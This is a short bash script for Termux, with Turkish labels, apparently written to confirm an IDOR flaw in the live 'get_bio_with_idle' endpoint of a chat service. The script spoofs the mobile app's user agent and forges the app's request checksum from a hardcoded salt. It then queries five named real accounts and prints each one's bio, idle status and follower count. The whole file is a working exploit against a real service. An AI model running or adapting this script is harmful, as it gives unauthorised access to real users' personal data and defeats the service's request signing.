#!/data/data/com.termux/files/usr/bin/bash

UA='Connected2/3.394.1822300963 (samsung SM-S931B; Android 17; Scale/2.00)'
NICK="test"
PW="test"

echo "================================================================"
echo " Test 2: get_bio_with_idle IDOR doğrulama"
echo " Sahte nick/pw: ${NICK}/${PW}"
echo "================================================================"

for TARGET in 8egy limonlupassta lazpinokyo grafipolar bipolar45; do
  O=$(python3 -c 'import random,string;print("".join(random.choices(string.ascii_letters+string.digits,k=32)))')
  CK=$(python3 -c "
s='${NICK}|${O}|${PW}|'
A=0x1003F; OFF=0x93; M=(1<<60)-1
sb='15CSD8J1B15A41MAS7D10UPM3G1T5'
h=0x1865
for ch in (s+sb).encode(): h=(h*A+ch+OFF)&M
print(h)
")
  
  echo "--- u=${TARGET} ---"
  curl -s --http2 --max-time 10 \
    "https://api.c2me.cc/b/get_bio_with_idle?enabled_check=1&u=${TARGET}&nick=${NICK}&password=${PW}&o=${O}&checksum=${CK}" \
    -H "User-Agent: ${UA}" \
    | python3 -c "import sys,json;d=json.load(sys.stdin);print('nick:',d.get('nick'),'| bio:',(d.get('bio') or '')[:40],'| idle:',d.get('idle'),'| followers:',d.get('follower_count'))" 2>/dev/null || echo "PARSE_ERR"
  
  sleep 0.6
done
